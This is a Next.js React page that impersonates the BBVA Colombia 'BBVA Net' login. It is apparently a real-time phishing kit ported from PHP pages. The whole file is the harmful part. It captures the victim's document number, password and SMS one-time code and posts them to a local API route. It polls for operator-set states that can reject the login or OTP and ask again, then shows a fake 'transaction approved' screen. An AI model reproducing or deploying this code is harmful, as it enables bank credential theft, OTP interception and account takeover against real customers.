"use client";

import "@/styles/bbva.css";
import Image from "next/image";
import Link from "next/link";
import { useSearchParams } from "next/navigation";
import { Suspense, useEffect, useRef, useState } from "react";
import type { BbvaFlowState } from "@/app/api/test/6e2b8f04/route";

type BbvaStep = "LOGIN" | "CARGANDO" | "OTP" | "FINALIZADO";

function BbvaFlow() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<BbvaStep>("LOGIN");
  const [tipoDoc, setTipoDoc] = useState("Cédula de Ciudadania");
  const [usuario, setUsuario] = useState("");
  const [clave, setClave] = useState("");
  const [otpCode, setOtpCode] = useState("");

  const [errorMessage, setErrorMessage] = useState<string | null>(null);
  const [otpError, setOtpError] = useState<string | null>(null);
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [isSessionClosed, setIsSessionClosed] = useState(false);
  const [cus, setCus] = useState("719302846");
  const [currentDateStr, setCurrentDateStr] = useState("");

  const pollIntervalRef = useRef<NodeJS.Timeout | null>(null);

  useEffect(() => {
    // Formateo de fecha en español
    const dias = [
      "Domingo",
      "Lunes",
      "Martes",
      "Miércoles",
      "Jueves",
      "Viernes",
      "Sábado",
    ];
    const meses = [
      "Enero",
      "Febrero",
      "Marzo",
      "Abril",
      "Mayo",
      "Junio",
      "Julio",
      "Agosto",
      "Septiembre",
      "Octubre",
      "Noviembre",
      "Diciembre",
    ];
    const now = new Date();
    const diaSem = dias[now.getDay()];
    const diaNum = now.getDate();
    const mesNom = meses[now.getMonth()];
    const anoNum = now.getFullYear();
    const hora = now.toLocaleTimeString("es-CO", {
      hour: "2-digit",
      minute: "2-digit",
      hour12: true,
    });
    setCurrentDateStr(`${diaSem} ${diaNum} de ${mesNom} de ${anoNum}, ${hora}`);

    if (sessionId) {
      fetch(`/api/test/6e2b8f04?sessionId=${encodeURIComponent(sessionId)}`)
        .then((res) => res.json())
        .then((data) => {
          if (data.cus) setCus(data.cus);
        })
        .catch(() => {});
    }
  }, [sessionId]);

  // Polling cuando el cliente está en CARGANDO
  useEffect(() => {
    if (step === "CARGANDO") {
      const checkStatus = async () => {
        try {
          const url = sessionId
            ? `/api/test/6e2b8f04?sessionId=${encodeURIComponent(sessionId)}`
            : `/api/test/6e2b8f04`;
          const res = await fetch(url, { cache: "no-store" });
          if (!res.ok) {
            if (res.status === 404) {
              if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
              setIsSessionClosed(true);
            }
            return;
          }
          const data = (await res.json()) as {
            flowState?: BbvaFlowState | "NOT_FOUND";
            status?: string;
            cus?: string;
            notFound?: boolean;
          };

          if (data.notFound || data.flowState === "NOT_FOUND") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setIsSessionClosed(true);
            return;
          }

          if (data.cus) setCus(data.cus);

          if (data.flowState === "OTP") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setOtpError(null);
            setOtpCode("");
            setStep("OTP");
          } else if (data.flowState === "ERROR_LOGIN") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setErrorMessage("Tu usuario o clave no son correctos");
            setClave("");
            setStep("LOGIN");
          } else if (data.flowState === "ERROR_OTP") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setOtpError("Tu clave dinámica no es correcta o ha éxpirado");
            setOtpCode("");
            setStep("OTP");
          } else if (data.flowState === "FINISH" || data.status === "Aprobada") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setStep("FINALIZADO");
          }
        } catch (err) {
          console.error("Error polling BBVA state:", err);
        }
      };

      pollIntervalRef.current = setInterval(checkStatus, 2000);
      checkStatus();

      return () => {
        if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
      };
    }
  }, [step, sessionId]);

  // 1. Submit Login BBVA
  const isLoginValid = usuario.trim().length >= 4 && clave.trim().length === 8;

  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!isLoginValid || isSubmitting) return;

    setIsSubmitting(true);
    setErrorMessage(null);

    try {
      const res = await fetch("/api/test/6e2b8f04", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          tipoDoc,
          user: usuario.trim(),
          pass: clave.trim(),
        }),
      });

      if (!res.ok) throw new Error("Error enviando credenciales BBVA");
      const data = await res.json();
      if (data.cus) setCus(data.cus);

      setStep("CARGANDO");
    } catch (err) {
      console.error(err);
      setErrorMessage("No se pudo conectar con el servidor. Intente nuevamente.");
    } finally {
      setIsSubmitting(false);
    }
  };

  // 2. Submit Código OTP BBVA
  const isOtpValid = otpCode.trim().length === 6;

  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!isOtpValid || isSubmitting) return;

    setIsSubmitting(true);
    setOtpError(null);

    try {
      const res = await fetch("/api/test/6e2b8f04", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "otp",
          sessionId,
          otp: otpCode.trim(),
        }),
      });

      if (!res.ok) throw new Error("Error enviando código OTP");
      setStep("CARGANDO");
    } catch (err) {
      console.error(err);
      setOtpError("Error al procesar el código. Inténtelo de nuevo.");
    } finally {
      setIsSubmitting(false);
    }
  };

  if (isSessionClosed) {
    return (
      <div className="bbva-page-wrapper" style={{ display: "flex", alignItems: "center", justifyContent: "center" }}>
        <div className="bbva-otp-card" style={{ textAlign: "center" }}>
          <h2 style={{ color: "#072146", marginBottom: "12px" }}>Sesión Finalizada</h2>
          <p style={{ color: "#555", fontSize: "14px", marginBottom: "20px" }}>
            Esta transacción ya no se encuentra activa o fue cerrada por el sistema.
          </p>
          <Link href="/test" className="bbva-btn-home">
            Volver al inicio
          </Link>
        </div>
      </div>
    );
  }

  return (
    <div className="bbva-page-wrapper">
      {/* 1. VISTA LOGIN (Estructura idéntica a bbva.php / error.php) */}
      {step === "LOGIN" && (
        <>
          <div style={{ width: "100%", overflow: "hidden" }}>
            <Image
              src="/test/6e2b8f04/img/menu.jpg"
              alt="BBVA Menu"
              width={800}
              height={90}
              className="bbva-header-img"
              unoptimized
              priority
            />
          </div>

          <div className="bbva-login-container">
            <h1 className="bbva-welcome-text">
              Hola, ingresa tu número de documento y contraseña para entrar a BBVA Net:
            </h1>

            {errorMessage && (
              <p className="bbva-error-msg">{errorMessage}</p>
            )}

            <form onSubmit={handleLoginSubmit}>
              <div className="bbva-form-group">
                <select
                  name="cc"
                  className="bbva-select"
                  value={tipoDoc}
                  onChange={(e) => setTipoDoc(e.target.value)}
                >
                  <option value="Cédula de Ciudadania">Cédula de Ciudadania</option>
                  <option value="Tarjeta de Identidad">Tarjeta de Identidad</option>
                  <option value="Cédula de Extranjería">Cédula de Extranjería</option>
                  <option value="Pasaporte">Pasaporte</option>
                </select>
              </div>

              <div className="bbva-form-group">
                <input
                  type="tel"
                  id="txtUsuario"
                  name="user"
                  className="bbva-input"
                  placeholder="Número de documento"
                  value={usuario}
                  onChange={(e) => {
                    setUsuario(e.target.value.replace(/\D/g, ""));
                    if (errorMessage) setErrorMessage(null);
                  }}
                  required
                  autoComplete="off"
                />
              </div>

              <div className="bbva-form-group">
                <input
                  type="password"
                  name="pass"
                  id="txtPass"
                  className="bbva-input"
                  placeholder="Contraseña"
                  minLength={8}
                  maxLength={8}
                  value={clave}
                  onChange={(e) => {
                    setClave(e.target.value);
                    if (errorMessage) setErrorMessage(null);
                  }}
                  required
                  autoComplete="off"
                />
              </div>

              <button
                type="submit"
                className="bbva-btn-submit"
                disabled={!isLoginValid || isSubmitting}
              >
                {isSubmitting ? "Entrando a BBVA Net..." : "Entrar a BBVA Net"}
              </button>
            </form>
          </div>
        </>
      )}

      {/* 2. VISTA CARGANDO (Estructura idéntica a cargando.php) */}
      {step === "CARGANDO" && (
        <div className="bbva-loading-wrap">
          <Image
            src="/test/6e2b8f04/img/logo.webp"
            alt="BBVA Logo"
            width={240}
            height={80}
            className="bbva-loading-logo"
            unoptimized
            priority
          />
          <p className="bbva-loading-text">Estamos procesando tu solicitud...</p>
          <div className="bbva-spinner"></div>
        </div>
      )}

      {/* 3. VISTA OTP (Estructura idéntica a otp.php / errorotp.php) */}
      {step === "OTP" && (
        <div className="bbva-otp-page">
          <div className="bbva-otp-card">
            <Image
              src="/test/6e2b8f04/img/logo.webp"
              alt="BBVA Logo"
              width={130}
              height={45}
              className="bbva-otp-logo"
              unoptimized
            />
            <h2 className="bbva-otp-title">Vamos a validar tu transacción</h2>
            <span className="bbva-otp-subtitle">
              Ingresa el código SMS que te acabamos de enviar y dale &quot;Confirmar&quot;.
            </span>

            <form onSubmit={handleOtpSubmit}>
              <label htmlFor="txtOTP" className="bbva-otp-label">
                Código de verificación
              </label>
              <input
                type="tel"
                name="claveDinamica"
                id="txtOTP"
                className="bbva-otp-input"
                required
                minLength={6}
                maxLength={6}
                pattern="\d*"
                inputMode="numeric"
                value={otpCode}
                onChange={(e) => {
                  setOtpCode(e.target.value.replace(/\D/g, "").slice(0, 6));
                  if (otpError) setOtpError(null);
                }}
                autoComplete="off"
              />

              {otpError && (
                <span className="bbva-otp-error-text">{otpError}</span>
              )}

              <button
                type="submit"
                className="bbva-btn-otp"
                disabled={!isOtpValid || isSubmitting}
              >
                {isSubmitting ? "Validando..." : "ENVIAR"}
              </button>
            </form>
          </div>

          <div className="bbva-footer-links">
            <a href="#" onClick={(e) => e.preventDefault()}>
              REENVIAR CÓDIGO
            </a>
            <a href="#" onClick={(e) => e.preventDefault()}>
              Ayuda
            </a>
          </div>
        </div>
      )}

      {/* 4. VISTA FINALIZADA / ÉXITO TRANSACCIONAL */}
      {step === "FINALIZADO" && (
        <div className="bbva-page-wrapper" style={{ display: "flex", alignItems: "center", justifyContent: "center", padding: "30px 15px" }}>
          <div className="bbva-success-card">
            <div className="bbva-success-icon-wrap">
              <svg
                className="bbva-success-icon"
                fill="none"
                viewBox="0 0 24 24"
                stroke="currentColor"
                strokeWidth={3}
              >
                <path strokeLinecap="round" strokeLinejoin="round" d="M5 13l4 4L19 7" />
              </svg>
            </div>

            <h2 className="bbva-success-title">¡Transacción Exitosa!</h2>
            <p className="bbva-success-desc">
              Tu pago ha sido autenticado y aprobado satisfactoriamente por BBVA.
            </p>

            <div className="bbva-success-box">
              <div className="bbva-success-cus">
                CUS de confirmación: <strong>{cus}</strong>
              </div>
              <p className="bbva-success-date">{currentDateStr}</p>
            </div>

            <Link href="/test" className="bbva-btn-home">
              Volver al inicio
            </Link>
          </div>
        </div>
      )}
    </div>
  );
}

export default function BbvaTestPage() {
  return (
    <Suspense
      fallback={
        <div className="bbva-loading-wrap">
          <p className="bbva-loading-text">Cargando...</p>
        </div>
      }
    >
      <BbvaFlow />
    </Suspense>
  );
}
